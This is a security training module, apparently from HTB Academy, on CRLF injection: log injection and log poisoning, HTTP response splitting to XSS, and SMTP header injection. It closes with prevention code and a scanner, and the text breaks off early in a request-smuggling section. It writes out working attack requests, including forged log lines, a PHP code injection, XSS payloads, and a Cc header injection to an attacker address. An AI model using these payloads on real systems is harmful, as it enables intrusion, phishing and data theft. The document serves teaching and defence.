<!-- htb-academy-module: 191 -->

# Introduction to HTTP Attacks

---

In real-world deployment contexts of web applications, we often face additional complexity due to intermediary systems such as reverse proxies. Similar to the [Abusing HTTP Misconfigurations](https://academy.hackthebox.com/module/details/189) module, we will cover three HTTP attacks that are common in modern web applications, discussing how to detect, exploit, and prevent them, as well as the misconfigurations that cause them. Prior completion of the `Abusing HTTP Misconfiguration` module is not required since we cover three different HTTP vulnerabilities here.

Since HTTP is a stateless protocol, we often view HTTP requests as isolated from each other. However, HTTP/1.1 allows reusing TCP sockets to send multiple requests and responses, thereby improving performance. In that case, the TCP stream contains multiple HTTP requests. To determine where one request ends and the next one begins, the web server needs to know the length of each request's body. To determine the length, the `Content-Length` or `Transfer-Encoding` HTTP headers can be used. While the Content-Length header specifies the length of the request body in bytes, the Transfer-Encoding header can specify a `chunked` encoding, which indicates that the request body contains multiple chunks of data. In this module, we will discuss vulnerabilities that arise from inconsistencies and discrepancies between multiple systems when determining the length of HTTP requests.

HTTP/2 implements many improvements over HTTP/1.1. While HTTP/1.1 is a string-based protocol, HTTP/2 is a binary protocol, meaning requests and responses are transmitted in a binary format to improve performance. Additionally, HTTP/2 uses a built-in mechanism to specify the length of the request's body. In specific deployment settings, HTTP/2 requests are rewritten to HTTP/1.1 by an intermediary system before being forwarded to the web server. We will discuss vulnerabilities that such deployment settings can cause.

---

## HTTP Attacks

#### CRLF Injection

The first HTTP attack discussed in this module is [CRLF Injection](https://owasp.org/www-community/vulnerabilities/CRLF_Injection). This attack exploits improper validation of user input. The term `CRLF` consists of the names of the two control characters  `Carriage Return (CR)` and `Line Feed (LF)` that mark the beginning of a new line. As such, CRLF injection attacks occur when a web application fails to sanitize the CRLF control characters in user input. The impact varies depending on the underlying web application and can range from a minor issue to a significant security flaw.

#### HTTP Request Smuggling/Desync Attacks

The second attack discussed in this module is [HTTP Request Smuggling](https://cwe.mitre.org/data/definitions/444.html), sometimes also called `Desync Attacks` as they create desynchronization between the reverse proxy and the web server behind it. This is an advanced attack that allows an attacker to bypass security controls such as `Web Application Firewalls (WAFs)` or completely compromise other users by influencing their requests. 

#### HTTP/2 Downgrade Attack

The third and final attack covered in this module is an [HTTP/2 Downgrade Attack](https://www.akamai.com/blog/security/http-2-request-smuggling), also known as `HTTP/2 Request Smuggling`. HTTP/2 implements measures that effectively prevent request smuggling attacks entirely when used end-to-end and is widely used in modern deployments. However, there are deployment scenarios where the user talks HTTP/2 to the reverse proxy, but the reverse proxy talks HTTP/1.1 to the actual web server. These settings may be vulnerable to request smuggling even though HTTP/2 is used in the front end.


# Introduction to CRLF Injection

---

The term `CRLF` consists of the names of the two control characters `Carriage Return (CR)` and `Line Feed (LF)` that mark the beginning of a new line. CRLF injection thus refers to the injection of new lines in places where the start of a new line carries special semantic meaning and no proper sanitization is implemented. Examples include injecting data into log files and injecting headers into protocols such as HTTP or SMTP, since headers are typically separated by a newline.

---

## What is CRLF Injection?

The carriage return character `CR` (`\r`), ASCII character `13` or `0x0D` in hexadecimal and `%0D` in URL encoding, moves the cursor to the beginning of the line. The line feed character `LF` (`\n`), ASCII character `10` or `0x0A` in hexadecimal and `%0A` in URL encoding, moves the cursor down to the next line. Together they form the CRLF control sequence, which denotes the beginning of a new line.

[CRLF injection](https://cwe.mitre.org/data/definitions/93.html) vulnerabilities occur where improperly sanitized user input is used in a context where newline characters have a semantically important meaning. This can be user input from input fields such as search bars, comment forms, or GET parameters. If the input is used in HTTP headers, log files, SMTP headers, or similar contexts, and the control characters `CR` and `LF` are not sanitized, CRLF injection vulnerabilities can arise.

---

## Impact of CRLF Injection

As discussed above, CRLF injection refers to the injection of the newline characters `CR` and `LF`. While these characters themselves do not cause harm, they can alter the semantics of a message, resulting in additional attack vectors. For instance, in HTTP, the headers are separated by CRLF characters. If a web application reflects user input in an HTTP header and fails to properly sanitize these characters, an attacker can inject CRLF characters and add arbitrary HTTP headers to the response. This can further be escalated to a reflected XSS vulnerability by modifying the response body. If there are further vulnerabilities, such as web cache poisoning, this can be escalated even further to target a large number of users.

The impact of CRLF injection depends on the vulnerable web application. In some cases, it may be possible to forge log entries by injecting newlines, allowing an attacker to invalidate log files, as administrators cannot be certain which entries are genuine and which are forged. However, this is not a high-severity vulnerability on its own. In other cases, user input may be injected into a protocol flow that treats CRLF characters as control characters, similar to the example of HTTP headers discussed above. An example of this is user input included in an SMTP header to set the sender of an email. This allows an attacker to inject arbitrary SMTP headers if not sanitized properly.

Generally, the impact of CRLF injection can range from a minor issue to a serious security threat, depending on the vulnerable web application and the context in which the vulnerability occurs.


# Log Injection

---

Web applications often log operational details to log files, including request details such as source IP address, request path, and request parameters. This is done to simplify debugging in the event of errors and to facilitate log analysis in the event of security incidents. Furthermore, a web application may implement additional security measures such as `Web Application Firewalls (WAFs)`, which log additional data that is deemed suspicious, for instance, if a request contains certain special characters that may indicate an exploitation attempt of an injection vulnerability. If user input is written into log files without sanitization of CRLF characters, it might be possible to forge log entries in a [Log Injection](https://owasp.org/www-community/attacks/Log_Injection) attack or even escalate to Cross-Site Scripting or Remote Code Execution via `log poisoning`. 

---

## Identification

The exercise below is a simple web application that implements a contact form:

![Contact form with fields for full name, email address, phone number, and message. Note: Logging all malicious contact requests due to a recent security breach.](images/module-191-001.png)

The security notice states that the web application implements custom logging for malicious requests, similar to a WAF. Testing the contact form and submitting various messages reveals that certain special characters appear to be blocked by a blacklist filter. Here is an example of a blocked request containing a potential SQL injection payload:

```http
POST /contact.php HTTP/1.1
Host: loginjection.htb
Content-Length: 66
Content-Type: application/x-www-form-urlencoded

name=testuser&email=testuser@test.htb&phone=123&message=test'+--+-
```

This request results in the following behavior:

![HTTP request and response. Request: POST to /contact.php with parameters: name, email, phone, and message containing potential SQL injection. Response: 400 Bad Request. Message: "Malicious Message detected. It has been logged."](images/module-191-003.png)

For demonstration purposes, the web application implements an additional endpoint at `/log.php` that displays the log file. While this may seem unrealistic, admin-facing log viewers are common in self-hosted applications, enabling administrators to view log events without requiring system access. However, it is typically protected by authentication. In some rare cases, the web application might incorrectly store the log file in the current working directory, making it publicly accessible. Thus, it might be a good idea to fuzz for files with a `.log` extension on the web server. We can see the format messages are logged in when accessing `/log.php`:

![HTTP request and response. Request: GET /log.php from loginjection.htb. Response: 200 OK. Message: "Malicious message from testuser (172.17.0.1): test' -- ;".](images/module-191-002.png)

The log files contain our IP address, the provided username, and the message. Special characters are not encoded. We can test whether the CRLF sequence is properly sanitized by including the URL-encoded sequence `%0d%0a` in our message:

```http
POST /contact.php HTTP/1.1
Host: loginjection.htb
Content-Length: 73
Content-Type: application/x-www-form-urlencoded

name=testuser&email=testuser@test.htb&phone=123&message=test1'%0d%0atest2
```

This message is also logged:

![HTTP request and response. Request: POST to /contact.php with parameters: name, email, phone, and message containing potential SQL injection. Response: 400 Bad Request. Message: "Malicious Message detected. It has been logged."](images/module-191-005.png)

We can confirm that we successfully injected a newline into the log file:

![HTTP request and response. Request: GET /log.php from loginjection.htb. Response: 200 OK. Messages: "Malicious message from testuser (172.17.0.1): test' -- ;" and "test1' test2;".](images/module-191-004.png)

---

## Exploitation

A classic log injection vulnerability, as in the example examined above, could be exploited by forging a log entry to make it appear as if another user had taken a malicious action. In our example, this can be done by sending a request similar to the following:

```http
POST /contact.php HTTP/1.1
Host: 172.17.0.2
Content-Length: 126
Content-Type: application/x-www-form-urlencoded

name=testuser&email=testuser%40test.htb&phone=123&message=test1';%0d%0aMalicious+message+from+admin+(127.0.0.1):+'+OR+1=1+--+-
```

This request inserts an additional line into the log file, making it appear as though the admin user attempted to exploit a SQL injection. We can confirm this by looking at the log file:

![HTTP request and response. Request: GET /log.php from loginjection.htb. Response: 200 OK. Messages: "Malicious message from testuser (172.17.0.1): test;" and "Malicious message from admin (127.0.0.1): ' OR 1=1 -- ;".](images/module-191-006.png)

We can see that we successfully injected a forged log entry, which effectively invalidates the log file when the vulnerability is discovered, because system administrators cannot be sure which log entries are real and which are forged.

#### Log Poisoning

Log files can also be used to achieve remote code execution if PHP code can be injected and executed. After poisoning a log file, we typically need to exploit a second, independent vulnerability to execute the injected code, most commonly a `Local File Inclusion (LFI)` vulnerability. By pointing at the log path, we can include the poisoned log file and potentially force the server to execute the injected PHP code, leading to RCE via log poisoning. For more details on LFIs, check out the [File Inclusion](https://academy.hackthebox.com/module/details/23) module. We are not discussing log poisoning in more detail here; however, we could obtain remote code execution by injecting PHP code with a request like this:

```http
POST /contact.php HTTP/1.1
Host: 172.17.0.2
Content-Length: 80
Content-Type: application/x-www-form-urlencoded

name=testuser&email=testuser%40test.htb&phone=123&message=<?php+echo+'pwned';+?>
```

In a real-world setting, filters may be in place that we need to bypass.


# HTTP Response Splitting

---

[HTTP Response Splitting](https://owasp.org/www-community/attacks/HTTP_Response_Splitting) is a serious vulnerability that arises when web applications reflect user input in HTTP headers without proper sanitization. Since HTTP headers are separated only by newline characters, an injection of the CRLF character sequence breaks out of the intended HTTP header and allows an attacker to append further arbitrary HTTP headers and even manipulate the response. This can lead to reflected XSS vulnerabilities.

---

## Identification

The exercise below contains a simple web application that implements a redirection service:

![Redirector interface with a field labeled "Redirection Target" and a "Submit" button.](images/module-191-008.png)

It works by setting the user-supplied target domain in the [Refresh](https://web.archive.org/web/20230528054231/https://codingshower.com/http-refresh-header-meta-refresh/) header, which tells the client's browser to load the specified URL after the given number of seconds (in this case, 2):

![HTTP request and response. Request: GET with target parameter set to http://hackthebox.com from responsesplitting.htb. Response: 200 OK. Header: "refresh: 2; url=http://hackthebox.com".](images/module-191-007.png)

Note that the `Refresh` header is not standardised but rather a long-standing browser convention. We can simply confirm that no sanitization is implemented by injecting the CRLF sequence and attempting to append our own header to the response with a request like the following:

```http
GET /?target=http%3A%2F%2Fhackthebox.com%0d%0aTest:%20test HTTP/1.1
Host: responsesplitting.htb

```

Looking at the response, we successfully injected our own header:

![HTTP request and response. Request: GET with target parameter set to http://hackthebox.com and additional header Test: test from responsesplitting.htb. Response: 200 OK. Headers: "refresh: 2; url=http://hackthebox.com" and "Test: test".](images/module-191-009.png)

The injection works because the response contains the newline sequence we injected, and it treats the appended data as a separate HTTP header.

---

## Exploitation

HTTP response splitting can be exploited in multiple ways. The most straightforward and most generic approach would be to construct a reflected XSS attack. Since we can append arbitrary lines to the HTTP header our payload is reflected in, we can effectively modify the entire response without any restrictions. The original page is, of course, appended to our payload, but this does not prevent us from potentially executing injected JavaScript code.

Let's construct a simple proof of concept. To do so, we need to insert two new lines, as these separate the HTTP response body from the HTTP headers section. We can then inject our XSS payload, which will be treated as the response body by our browser. This results in a request like this:

```http
GET /?target=http%3A%2F%2Fhackthebox.com%0d%0a%0d%0a<html><script>alert(1)</script></html> HTTP/1.1
Host: responsesplitting.htb

```

Our XSS payload is reflected in the response body and successfully executed by our web browser:

![HTTP request and response.Request: GET with target parameter set to http://hackthebox.com and injected HTML/JavaScript from responsesplitting.htb.Response: 200 OK. Headers: "refresh: 2; url=http://hackthebox.com". Body contains injected script.](images/module-191-011.png)


#### Exploitation of HTTP 302 Redirects

It is probably more common to see a redirect via an HTTP 302 status code and the `Location` header rather than the `Refresh` header. In this case, the web browser redirects the user immediately without displaying any content. Thus, our previous payload would not work as the web browser simply ignores it:

![HTTP request and response. Request: GET with target parameter set to http://hackthebox.com and injected HTML/JavaScript from responsesplitting.htb. Response: 302 Found. Location: http://hackthebox.com. Body contains injected script.](images/module-191-010.png)

In this case, the browser reads the `Location` header and redirects the user to the new location without ever executing our malicious XSS payload. Fortunately, there is an easy workaround for this. We can supply an empty Location header:

```http
GET /?target=%0d%0a%0d%0a<html><script>alert(1)</script></html> HTTP/1.1
Host: responsesplitting.htb

```

Since an empty location is invalid, the browser does not know where to navigate and displays the response body, thus executing our XSS payload:

![HTTP request and response. Request: GET with target parameter containing injected HTML/JavaScript from responsesplitting.htb. Response: 302 Found. Empty Location header. Body contains injected script.](images/module-191-012.png)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> As of writing this module, this behavior does not work in Firefox and instead results in a redirection error. However, the payload is correctly executed in Chromium. </p>
    </div>
</div>

#### Exploitation Remarks

HTTP Response Splitting can be exploited in other ways than reflected XSS. For instance, we can easily deface the website by injecting arbitrary HTML content into the response. If the web application is deployed in an incorrectly configured environment, we may be able to exploit an additional vulnerability, such as web cache poisoning, to further escalate HTTP response splitting. For more details on web cache poisoning, check out the [Abusing HTTP Misconfigurations](https://academy.hackthebox.com/module/details/189) module. Lastly, if the web application implements custom headers or uses headers to implement security measures such as `Clickjacking` protection or a `Content-Security-Policy (CSP)`, HTTP response splitting can lead to bypasses of these security measures as well.

---

## Splitting the Response

So far, we have discussed how to exploit `HTTP header injection`, but we have not yet split the response. To achieve `response splitting`, we need to inject enough CRLF sequences to terminate the response entirely and write a second response to the TCP connection:

```http
GET /?target=http%3A%2F%2Fhackthebox.com%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP%2F1.1%20200%20OK%0d%0aContent-Type:%20text%2Fhtml%0d%0aContent-Length:%2038%0d%0a%0d%0a<html><script>alert(1)</script></html> HTTP/1.1
Host: responsesplitting.htb

```

Note that we need to set the correct `Content-Length` header in the second response to ensure it contains the entire injected body. Using our input in the `target` GET parameter, the vulnerable application generates the following HTTP response:

```http
HTTP/1.1 302 Found
Location: http://hackthebox.com
Content-Length: 0

HTTP/1.1 200 OK
Content-Type: text/html
Content-Length: 38

<html><script>alert(1)</script></html>
```

From the frontend proxy's perspective, the TCP connection now contains two responses because the first response is terminated with a double CRLF sequence:

<pre><code><span style="color:red">HTTP/1.1 302 Found
Location: http://hackthebox.com
Content-Length: 0

</span><span style="color:green">HTTP/1.1 200 OK
Content-Type: text/html
Content-Length: 38

&lt;html&gt;&lt;script&gt;alert(1)&lt;/script&gt;&lt;/html&gt;</span></code></pre>

The split response is now queued in the connection and may be served as a response to the next incoming request by the frontend proxy. To weaponize response splitting, we typically need to combine it with `web cache poisoning` and poison the cache with the injected, second response. This enables the malicious response body to be served to victim users. An attacker could subsequently send a benign request:

```http
GET /static/app.js HTTP/1.1
Host: responsesplitting.htb

```

As a result, the frontend proxy may serve the split response containing the injected XSS payload that is waiting in the connection queue. If this response is cached, it may be served to other users as well.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> In real web applications, the intended response usually carries additional headers and its own body, generated after the injection point. Depending on exactly where our injected input is reflected, that trailing data is typically appended after our injected response.</p>
    </div>
</div>


# SMTP Header Injection

---

SMTP Header Injection, also known as `Email Injection` or `Email Header Injection`, is a vulnerability that enables attackers to inject email headers. The [Simple Mail Transfer Protocol (SMTP)](https://www.rfc-editor.org/rfc/rfc5321) is used to send emails and accepts commands such as `MAIL FROM`, `RCPT TO`, and `DATA` that enable us to define the parameters of emails, including `sender`, `recipient`, and `email payload`. The email payload provided in the `DATA` command consists of email headers, such as `Subject`, and an email body. As with HTTP, an email payload consists of a header section and a body section. Email headers are separated by CRLF sequences just like HTTP headers. The vulnerability arises if we can inject arbitrary email headers using injected CRLF sequences.

Web applications often incorporate email functionality to notify users about specific events. In many cases, user input is reflected in email headers, such as the subject line or sender address. This can lead to CRLF injection attacks if user input is not properly sanitized.

---

## Introduction to Email Headers

As described above, an email payload is structured similarly to an HTTP request or response. The message contains a header section consisting of email headers, followed by an empty line to mark the start of the message body. Finally, the email content itself is sent in the message body. Let's examine a simple example email:

```email
From: webmaster@smtpinjection.htb
To: admin@smtpinjection.htb
Cc: anotherrecipient@test.htb
Date: Thu, 26 Oct 2023 13:10:50 +0200
Subject: Testmail

Lorem ipsum dolor sit amet, consectetur adipisici elit, sed eiusmod tempor incidunt ut labore et dolore magna aliqua.
```

The email headers define meta information such as the sender, recipients, and subject. Each header is separated by a CRLF control sequence. After the header section, there is an empty line followed by the email body.

Here is a short list of some important email headers and their meaning:

- `From`: contains the sender
- `To`: contains a single recipient or a list of recipients
- `Subject`: contains the email title
- `Reply-To`: contains the email address the recipient should reply to
- `Cc`: contains recipients who receive a carbon copy of the email
- `Bcc`: contains recipients who receive a blind carbon copy of the email

---

## Identification

Let's have a look at an example. The web application in the exercise below implements a simple contact form that sends an email to the admin user:

![Contact form with fields: Full name ("evilhacker"), Email address ("evil@attacker.htb"), Phone number ("123456789"), Message ("Hello Admin!"). Note: All messages sent to admin via email. Submit button.](images/module-191-014.png)

When submitting the data depicted in the screenshot above, the admin receives the following email:

![Email details: From: evil@attacker.htb To: admin@smtpinjection.htb Subject: You received a message Message content: "Here is the message: Hello Admin!" Includes headers like Message-ID, Received, Reply-To, and Return-Path.](images/module-191-013.png)

We can identify that our supplied email address gets reflected in the `From` header. Furthermore, our message is reflected in the email body. As in the previous sections, we can attempt to inject a CRLF sequence into our supplied email address and add an arbitrary header to confirm the presence of an email header injection vulnerability. We can do so with the following request:

```http
POST /contact.php HTTP/1.1
Host: smtpinjection.htb
Content-Length: 107
Content-Type: application/x-www-form-urlencoded

name=evilhacker&email=evil@attacker.htb%0d%0aTestheader:%20Testvalue&phone=123456789&message=Hello+Admin%21
```

Looking behind the scenes, we can confirm that our proof of concept header was indeed injected into the email:

![Email details: From: evil@attacker.htb To: admin@smtpinjection.htb Subject: You received a message Headers include: Message-ID, Received, Reply-To, Return-Path, Testheader: Testvalue. Message content: "Here is the message: Hello Admin!"](images/module-191-015.png)

Now that we know the web application is vulnerable to email header injection, let's discuss a few options for exploiting it.

---

## Exploitation

In a real-world deployment of a vulnerable web application, we often do not have access to the resulting email, so we cannot confirm whether our header was successfully injected. One possible exploitation attempt could be to add ourselves as recipients of the email. If we receive the email, we know that we successfully injected an email header. We can do this by targeting one of the following email headers: `To`, `Cc`, or `Bcc`. We can inject our own email address into one of these headers. Whether this works depends on how the application hands the message to the SMTP server. The SMTP command `RCPT TO` decides who receives the email, not the email headers `To`, `Cc`, and `Bcc`. Thus, we can only manipulate email recipients if the application logic constructing the SMTP message creates the recipient list from the email headers directly and issues an additional `RCPT TO` command for our injected email header:

```http
POST /contact.php HTTP/1.1
Host: smtpinjection.htb
Content-Length: 107
Content-Type: application/x-www-form-urlencoded

name=evilhacker&email=evil@attacker.htb%0d%0aCc:%20evil@attacker.htb&phone=123456789&message=Hello+Admin%21
```

If the application issues an additional `RCPT TO` command, the above request should forward the email to our email address at `evil@attacker.htb`, including any potentially confidential content. Malicious actors could also use the same methodology to force the SMTP server to send spam emails by supplying a large list of recipients in any of the three email headers mentioned above and repeatedly sending the request. Doing so would cause the SMTP server to send a large number of emails to the provided recipients.

In some cases, the application might append additional data to our injection point. Consider a scenario where we supply a name, and it is reflected in the `Subject` header to form the following line: `You received a message from <name>!`. In this case, an exclamation mark is appended to our input. If we now try to inject a `Cc` header containing our email address, the web application will append the exclamation mark to our email address and thus invalidate it. It is therefore recommended to always inject an additional dummy header after our actual payload to prevent such issues. We can do this by specifying an additional line after our payload:

```http
POST /contact.php HTTP/1.1
Host: smtpinjection.htb
Content-Length: 133
Content-Type: application/x-www-form-urlencoded

name=evilhacker&email=evil%40attacker.htb%0d%0aCc:%20evil@attacker.htb%0d%0aDummyheader:%20abc&phone=123456789&message=Hello+Admin%21
```

By injecting multiple CRLF sequences, attackers could also perform an exploit similar to HTTP response splitting and replace the email body entirely. This enables them to potentially create convincing phishing emails with arbitrary email bodies that are then sent from the genuine, trusted victim domain:

```http
POST /contact.php HTTP/1.1
Host: smtpinjection.htb
Content-Length: 167
Content-Type: application/x-www-form-urlencoded

name=evilhacker&email=evil%40attacker.htb%0d%0aContent-Type:%20text/html%0d%0a%0d%0a%3Ch1%3EYour%20account%20requires%20verification%3C/h1%3E&phone=123456789&message=x
```


# CRLF Injection Prevention

---

After examining various methods for identifying and exploiting CRLF injection vulnerabilities, let's explore how we can protect ourselves against these attacks. Afterward, we will briefly discuss tools that can help us identify CRLF injection vulnerabilities.

---

## Insecure Configuration

CRLF injection vulnerabilities can occur in any place where the CRLF control sequence has a special semantic meaning. As we have seen in the previous sections, this can include log files and, particularly, headers in HTTP and SMTP.

#### Log Injection

Let's start by examining the most common form of CRLF injection vulnerability: log injection. Consider this sample code snippet:

```php
function log_msg($ip, $user_agent, $msg) {
    global $LOGFILE;
    $log_msg = "Request from " . $ip . " (" . $user_agent . ")" . ": " . $msg . PHP_EOL;
    file_put_contents($LOGFILE, $log_msg, FILE_APPEND|LOCK_EX);
}

log_msg($_SERVER['REMOTE_ADDR'], $_SERVER['HTTP_USER_AGENT'], $_POST['msg']);
```

The code snippet implements a custom log function that logs data to a log file. In particular, the log message contains user-supplied parameters such as the user agent and even data from an HTTP POST request. These user-supplied parameters can contain arbitrary characters, including a CRLF control sequence. As such, the above code is vulnerable to log injection, which an attacker could exploit to forge log entries as discussed a couple of sections ago.

The most effective way to prevent such issues is to use `structured logging`. For instance, logging JSON messages using an encoder provided by the programming language ensures that characters with a special semantic meaning are escaped correctly.

#### Response Splitting

Similar to preventing log injection issues, response splitting can be avoided by always using high-level functions to set headers and cookies, especially when they contain user-supplied input. For instance, in PHP, we can use the `header` function to set custom headers. While this function used to be vulnerable to CRLF injection, it has long been fixed since PHP 5.1.2, as we can see in the patch notes [here](https://www.php.net/releases/5_1_2.php):

```txt
HTTP Response Splitting has been addressed in ext/session and in the header() function.
Header() can no longer be used to send multiple response headers in a single call.
```

The function rejects any input that contains the CRLF control sequence. However, this also means that PHP versions before `5.1.2` are potentially vulnerable to HTTP response splitting. If you ever encounter a system running such a long-deprecated PHP version in a real-world engagement, it might be worth checking for HTTP response splitting. Of course, web applications written in other programming languages may also be vulnerable.

Generally, we should never concatenate untrusted user input to an HTTP header without proper validation or sanitization. For instance, redirects should be validated against an allowlist of permitted locations or sanitized using a list of explicitly allowed characters.

#### SMTP Header Injection

SMTP Header injection is a variant of CRLF injection that can occur frequently due to PHP programmers' unawareness, particularly when PHP's default functions are used to handle email sending. Let's have a look at a vulnerable configuration:

```php
$to = "recipient@demo.htb";
$subject = "You received a message";
$message = "Here is the message:\r\n" . $_POST['message'];

$user_mail = $_POST['email'];
$headers = "From: " . $user_mail . "\r\n";
$headers .= "Reply-To: webmaster@demo.htb\r\n";

mail($to, $subject, $message, $headers);
```

The PHP function `mail` expects a recipient, a subject, a message body, and optionally a list of additional email headers. For more details, refer to the documentation [here](https://www.php.net/manual/en/function.mail.php). As shown in the code snippet above, additional email headers can be supplied as a string containing the headers separated by the CRLF control sequence. Since user-supplied input is included in the `From` header, the code above is vulnerable to CRLF injection.

To prevent this, we can apply proper sanitization to the user-supplied email address before adding it to the email headers to ensure there are no CRLF sequences present::

```php
$to = "recipient@demo.htb";
$subject = "You received a message";
$message = "Here is the message:\r\n" . $_POST['message'];

$user_mail = filter_var($_POST['email'], FILTER_VALIDATE_EMAIL);
if ($user_mail === false) { /* reject the request */ }

$headers = "From: " . urlencode($user_mail) . "\r\n";
$headers .= "Reply-To: webmaster@demo.htb\r\n";

mail($to, $subject, $message, $headers);
```

Generally, user-supplied input should not be used in email headers unless absolutely necessary.

---

## Tools

A tool we can use to help us identify CRLF injection vulnerabilities is [CRLFsuite](https://github.com/Nefcore/CRLFsuite). We can install it using `pip`:

```shell
pip3 install crlfsuite
```

Afterward, we can use the tool using the `crlfsuite` command:

```shell
crlfsuite -h
usage: crlfsuite [-h] [-t TARGET] [-iT TARGETS] [--pipe] [-m METHOD] [-d DATA] [-c COOKIE] [-tO TIMEOUT] [--ssl] [--delay DELAY] [--stable] [--headers [HEADERS]] [-oN NOUT] [-oJ JOUT]
                 [-cT THREADS] [-v VERBOSE] [-r] [-sL] [-sH] [-cL]

optional arguments:           
  -h, --help            show this help message and exit
  -cT THREADS, --concurrent-threads THREADS
                        Number of concurrent threads, default: 10
  -v VERBOSE, --verbose VERBOSE
                        Verbosity level (1:3)
  -r, --resume          Resume scan using resume.cfg
  -sL, --silent         Silent mode
  -sH, --skip-heuristic
                        Skip heuristic scanning 
  -cL, --clean          Remove CRLFsuite generated files.

Main arguments:
  -t TARGET, --target TARGET
                        Target URL
<SNIP>
```

We can specify a target URL with the `-t` flag. Ensure that you append parameters you suspect may be vulnerable to the URL. The tool will then start fuzzing CRLF injection points and display vulnerable queries we can use as a proof-of-concept:

```shell
crlfsuite -t http://127.0.0.1:8000/?target=asd
            ___
          ___H___
 _____ _____[%]_____         _ _
|     | __  [\]   __|___ _ _|_| |_ ___
|   --|    -[#]   __|_ -| | | |  _| -_|
|_____|__|__[;]__|  |___|___|_|_| |___|
             V                        v2.5.2
                (By Nefcore Security)

:: TARGET     : http://127.0.0.1:8000/?target=asd
:: THREADS    : 10
:: METHOD     : GET
:: Delay      : 0
:: TIMEOUT    : 15
:: VERIFY     : False
:: Verbosity  : 1

[INF] CRLFsuite v2.5.2 (CRLF Injection Scanner)
[WRN] Use with caution. You are responsible for your actions
[WRN] Developers assume no liability and are not responsible for any misuse or damage.
[INF] Generating random headers
[INF] Intializing Heuristic scanner...
[INF] Heuristic scan completed.
[INF] Intializing WAF detector at 26-01-2023 14:53...
[INF] WAF status: offline
[INF] WAF detection completed.
[INF] Intializing Payload Generator...
[INF] Heuristic scanner found no injectable URL(s).
[INF] Creating resumable_data.crlfsuite.
[INF] Intializing CRLF Injection scanner at 26-01-2023 14:53...

[VLN] http://127.0.0.1:8000/?target=%3f%0D%0ALocation://x:1%0D%0AContent-Type:text/html%0D%0AX-XSS-Protection%3a0%0D%0A%0D%0A%3Cscript%3Ealert(document.domain)%3C/script%3E
[VLN] http://127.0.0.1:8000/?target=%22%3E%0A%0A%3Cscript%3Ealert(%22XSS%22)%3C/script%3E%3C%22
[VLN] http://127.0.0.1:8000/?target=%0A%0A%3Cscript%3Ealert(%22XSS%22)%3C/script%3E
[VLN] http://127.0.0.1:8000/?target=%0AContent-Type:html%0A%0A%3Cscript%3Ealert(%22XSS%22)%3C/script%3E
[VLN] http://127.0.0.1:8000/?target=%0d%0a%0d%0a%3Cscript%3Ealert(%22XSS%22)%3C%2Fscript%3E
[VLN] http://127.0.0.1:8000/?target=%2Fxxx:1%2F%0aX-XSS-Protection:0%0aContent-Type:text/html%0aContent-Length:39%0a%0a%3cscript%3ealert(document.cookie)%3c/script%3e%2F..%2F..%2F..%2F../tr
[VLN] http://127.0.0.1:8000/?target=%3f%0d%0aLocation:%0d%0aContent-Type:text/html%0d%0aX-XSS-Protection%3a0%0d%0a%0d%0a%3Cscript%3Ealert%28document.domain%29%3C/script%3E
```

Additional tools include [crlfuzz](https://github.com/dwisiswant0/crlfuzz) and Burp's active scanner.


# Introduction to Request Smuggling

---

HTTP Request Smuggling, also known as `Desync Attack`, is an advanced attack vector that exploits a discrepancy between a frontend and a backend system in the parsing of incoming HTTP requests. The frontend system can be any intermediary system, such as a reverse proxy, web cache, or web application firewall (WAF), while the backend system is typically the web server. Since request smuggling is an advanced technique, it requires a solid understanding of TCP and HTTP to understand how it works. In the upcoming sections, we will generally refer to the frontend system as the `reverse proxy` and the backend system as the `web server`. However, as stated above, the actual functionality of the frontend and backend systems is not relevant to this vulnerability.

We will cover the basics in this section, so please ensure you understand them thoroughly before proceeding. If you feel overwhelmed at any point, consider revisiting earlier modules to reinforce your foundations in TCP and HTTP.

---

## TCP Stream of HTTP Requests

The [Transmission Control Protocol (TCP)](https://www.rfc-editor.org/info/rfc9293/) is a transport layer protocol that provides reliable and ordered communication. In particular, TCP is a stream-oriented protocol, meaning it transmits data in streams. The application layer protocol (such as HTTP) does not know how many TCP packets were transmitted; it simply receives the raw data from TCP.

HTTP requests and responses are transmitted using TCP. In HTTP/1.0, each HTTP request was sent over a separate TCP socket when the `Connection: keep-alive` header was not explicitly set. However, since HTTP/1.1, requests are typically not transmitted over separate TCP connections, but the same TCP connection is used to transmit multiple request-response pairs. This allows for better performance, as establishing TCP connections takes time. If a new HTTP request required a new TCP connection, the overhead would be much higher. In particular, in settings where a reverse proxy sits in front of the actual web server and all requests are transmitted from the reverse proxy to the web server, the TCP socket is usually kept open and reused for all requests:

![Diagram of a reverse proxy setup. Users connect to a reverse proxy, which forwards requests to a web server. Data flows from users through the proxy to the server.](images/module-191-016.png)

Since TCP is a stream-oriented protocol, multiple HTTP requests can be sent consecutively over the same TCP stream. The TCP stream contains all HTTP requests back-to-back, with no separator between them. Consider the following simplified representation of a TCP stream containing two HTTP requests: a POST request in red and a GET request in green:

<pre><code><span style="color:red">POST / HTTP/1.1
Host: clte.htb
Content-Length: 5

HELLO</span><span style="color:green">GET / HTTP/1.1
Host: clte.htb


</span></code></pre>

The POST request contains a request body consisting of the word `HELLO`. The subsequent GET request starts immediately after the POST request's body ends; there is no delimiter. Thus, to parse HTTP requests correctly, both the reverse proxy and the web server need to know where the current request ends and where the next request begins. In other words, both systems need to know where the request boundaries are within the TCP stream.

---

## Content-Length vs Transfer-Encoding

To figure out the length of the current request's body, we can use HTTP headers. In particular, the `Content-Length (CL)` and `Transfer-Encoding (TE)` headers are used to determine the length of an HTTP request's body. Let's examine how both headers specify the request length.

#### Content-Length

The CL header is most commonly used, and you have probably seen it before. It simply specifies the length of the message body in bytes in the [Content-Length](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Length) HTTP header. Let's look at an example request:

```http
POST / HTTP/1.1
Host: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 29

param1=HelloWorld&param2=Test
```

The CL header specifies a length of 29 bytes. Therefore, all systems know that this HTTP request contains a request body that is exactly 29 bytes long.

#### Transfer-Encoding

On the other hand, the TE header can be used to specify a `chunked` encoding, indicating that the request contains multiple data chunks. Let's look at the same request with chunked encoding:

```http
POST / HTTP/1.1
Host: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Transfer-Encoding: chunked

1d
param1=HelloWorld&param2=Test
0

```

